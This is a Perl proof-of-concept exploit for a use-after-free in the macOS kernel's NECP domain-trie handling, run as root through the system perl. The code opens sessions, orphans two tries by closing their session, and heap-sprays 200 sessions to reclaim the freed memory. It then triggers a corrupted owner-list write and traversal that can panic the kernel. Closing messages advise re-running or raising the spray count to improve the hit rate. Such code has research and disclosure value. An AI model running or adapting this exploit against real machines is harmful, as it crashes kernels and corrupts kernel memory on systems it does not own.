#!/usr/bin/perl
use strict;
use warnings;
use bytes;

use POSIX qw(close);

use constant SYS_NECP_SESSION_OPEN => 522;
use constant SYS_NECP_SESSION_ACTION => 523;

use constant NECP_SESSION_ACTION_ADD_DOMAIN_TRIE => 15;
use constant NECP_SESSION_ACTION_REMOVE_DOMAIN_TRIE => 16;
use constant NECP_SESSION_ACTION_REMOVE_ALL_DOMAIN_TRIES => 17;

use constant NET_TRIE_NODE_SIZE => 10;
use constant CHILD_MAP_SIZE => 96;
use constant FIRST_PRINTABLE_ASCII => 32;
use constant NULL_TRIE_IDX => 0xffff;
use constant DEFAULT_SPRAY_COUNT => 200;

sub usage {
    my ($prog) = @_;
    print "usage: sudo /usr/bin/perl $prog [--spray-count N] [--smoke] [--debug]\n";
    print "       --smoke verifies platform/root reachability without triggering UAF\n";
}

sub parse_options {
    my %opts = (
        spray_count => DEFAULT_SPRAY_COUNT,
        smoke => 0,
        debug => 0,
    );

    for (my $i = 0; $i < @ARGV; $i++) {
        if ($ARGV[$i] eq "--spray-count") {
            die "[-] --spray-count needs a value\n" if $i + 1 >= @ARGV;
            die "[-] invalid spray count\n" unless $ARGV[$i + 1] =~ /^\d+$/;
            $opts{spray_count} = int($ARGV[$i + 1]);
            die "[-] spray count must be 1..4096\n"
                if $opts{spray_count} < 1 || $opts{spray_count} > 4096;
            $i++;
        } elsif ($ARGV[$i] eq "--smoke") {
            $opts{smoke} = 1;
        } elsif ($ARGV[$i] eq "--debug") {
            $opts{debug} = 1;
        } elsif ($ARGV[$i] eq "-h" || $ARGV[$i] eq "--help") {
            usage($0);
            exit 2;
        } else {
            usage($0);
            die "[-] unknown option: $ARGV[$i]\n";
        }
    }

    return %opts;
}

my %opts = parse_options();

sub necp_session_open {
    my $fd = syscall(SYS_NECP_SESSION_OPEN, 0);
    die "[-] necp_session_open failed: $!\n" if $fd < 0;
    return $fd;
}

sub necp_session_action {
    return syscall(SYS_NECP_SESSION_ACTION, $_[0], $_[1],
        $_[2], $_[3], $_[4], $_[5]);
}

sub build_trie_request {
    my $leaf_byte = "a";
    my $nodes_count = 2;
    my $maps_count = 1;
    my $bytes_count = length($leaf_byte);

    my $nodes_mem = NET_TRIE_NODE_SIZE * $nodes_count;
    my $maps_mem = CHILD_MAP_SIZE * 2 * $maps_count;
    my $bytes_mem = $bytes_count;
    my $total_mem = $nodes_mem + $maps_mem + $bytes_mem;

    my $root_node = pack("v5",
        0,          # start
        0,          # length/is_leaf
        0,          # child_map index
        0,          # metadata
        0);         # metadata_length
    my $leaf_node = pack("v5",
        0,          # start: byte offset of "a"
        0x8001,     # length=1, is_leaf=1
        NULL_TRIE_IDX,
        0,          # metadata
        0);         # metadata_length

    my @child_map = (NULL_TRIE_IDX) x CHILD_MAP_SIZE;
    $child_map[ord($leaf_byte) - FIRST_PRINTABLE_ASCII] = 1;

    return pack("V10",
        0,          # id
        $total_mem,
        $nodes_mem,
        $maps_mem,
        $bytes_mem,
        $nodes_count,
        $maps_count,
        $bytes_count,
        0,          # partial_match_terminator
        0) .        # flags
        $root_node .
        $leaf_node .
        pack("v" . CHILD_MAP_SIZE, @child_map) .
        $leaf_byte;
}

sub add_domain_trie {
    my ($fd) = @_;
    my $req = build_trie_request();
    my $trie_id_buf = "\0" x 4;
    $! = 0;
    my $ret = necp_session_action($fd, NECP_SESSION_ACTION_ADD_DOMAIN_TRIE,
        $req, length($req), $trie_id_buf, length($trie_id_buf));

    if ($opts{debug}) {
        printf "    add_domain_trie debug: ret=%d errno=%s id_bytes=%02x %02x %02x %02x req_len=%d\n",
            $ret, "$!",
            (map { ord(substr($trie_id_buf, $_, 1)) } (0 .. 3)),
            length($req);
    }

    if ($ret != 0) {
        print "    add_domain_trie failed: errno=$! ret=$ret\n";
        return 0;
    }

    my $trie_id = unpack("V", $trie_id_buf);
    if ($trie_id == 0 && $ret == 0) {
        print "    add_domain_trie returned id=0 with ret=0; treating as failure\n";
    }
    return $trie_id;
}

sub remove_domain_trie {
    my ($fd, $trie_id) = @_;
    my $in = pack("V", $trie_id);
    return necp_session_action($fd, NECP_SESSION_ACTION_REMOVE_DOMAIN_TRIE,
        $in, length($in), 0, 0);
}

sub remove_all_domain_tries {
    my ($fd) = @_;
    return necp_session_action($fd, NECP_SESSION_ACTION_REMOVE_ALL_DOMAIN_TRIES,
        0, 0, 0, 0);
}

sub smoke_test {
    print "[*] Smoke mode: open session, add trie, remove all, close\n";
    my $fd = necp_session_open();
    print "[+] necp_session_open fd=$fd\n";

    my $trie_id = add_domain_trie($fd);
    die "[-] failed to add smoke trie\n" if $trie_id == 0;
    print "[+] ADD_DOMAIN_TRIE id=$trie_id\n";

    my $ret = remove_all_domain_tries($fd);
    print "[+] REMOVE_ALL_DOMAIN_TRIES ret=$ret errno=$!\n";
    close($fd);
    print "[+] Smoke complete\n";
}

print "[*] NECP domain trie UAF PoC via Apple-signed /usr/bin/perl\n";
print "[*] Bug: necp_delete_session() does not clean up domain tries\n";
print "[*] Spray count: $opts{spray_count}\n\n";

if ($opts{smoke}) {
    smoke_test();
    exit 0;
}

print "[1] Opening NECP session A...\n";
my $fd_a = necp_session_open();
print "[+] Session A fd = $fd_a\n";

print "[2] Adding two domain tries to session A...\n";
my $trie_id1 = add_domain_trie($fd_a);
die "[-] Failed to add first trie\n" if $trie_id1 == 0;
print "[+] Trie 1 created: ID = $trie_id1\n";

my $trie_id2 = add_domain_trie($fd_a);
die "[-] Failed to add second trie\n" if $trie_id2 == 0;
print "[+] Trie 2 created: ID = $trie_id2\n";
print "[+] Owner list: trie2($trie_id2) -> trie1($trie_id1)\n";

print "[3] Closing session A (tries stay orphaned)...\n";
close($fd_a);
print "[+] Session A freed. trie2.owner_chain.le_prev is now dangling\n";

print "[4] Heap spraying $opts{spray_count} sessions to reclaim freed memory...\n";
my @spray_fds;
my $spray_ok = 0;
for (my $i = 0; $i < $opts{spray_count}; $i++) {
    my $fd = syscall(SYS_NECP_SESSION_OPEN, 0);
    if ($fd < 0) {
        push @spray_fds, -1;
        next;
    }

    push @spray_fds, $fd;
    add_domain_trie($fd);
    $spray_ok++;
}
print "[+] Sprayed $spray_ok sessions\n";

select(undef, undef, undef, 0.05);

print "[5] Opening clean session and removing orphaned trie2 (ID=$trie_id2)...\n";
my $fd_trigger = necp_session_open();
my $ret = remove_domain_trie($fd_trigger, $trie_id2);
if ($ret != 0) {
    print "[-] REMOVE_DOMAIN_TRIE failed: errno=$! ret=$ret\n";
    close($fd_trigger);
    goto CLEANUP;
}
print "[+] UAF write completed. trie1 injected into sprayed session owner list\n";

print "[6] Triggering corrupted list traversal on sprayed sessions...\n";
print "    this may panic the kernel when the corrupted session is hit\n";
for my $fd (@spray_fds) {
    next if $fd < 0;
    remove_all_domain_tries($fd);
}

print "[+] All sprayed sessions cleaned. If no panic yet, force global list walk...\n";
$ret = remove_domain_trie($fd_trigger, $trie_id1);
print "[+] Second removal of trie1: ret=$ret errno=$!\n";
close($fd_trigger);

CLEANUP:
print "[7] Closing sprayed sessions...\n";
for my $fd (@spray_fds) {
    close($fd) if $fd >= 0;
}

print "\n[*] PoC complete. Check kernel logs / panic report.\n";
print "[*] On KASAN: dmesg | grep -i kasan\n";
print "[*] On production: if still running, the UAF write hit an unused region.\n";
print "[*] Re-run several times or increase --spray-count to improve hit rate.\n";
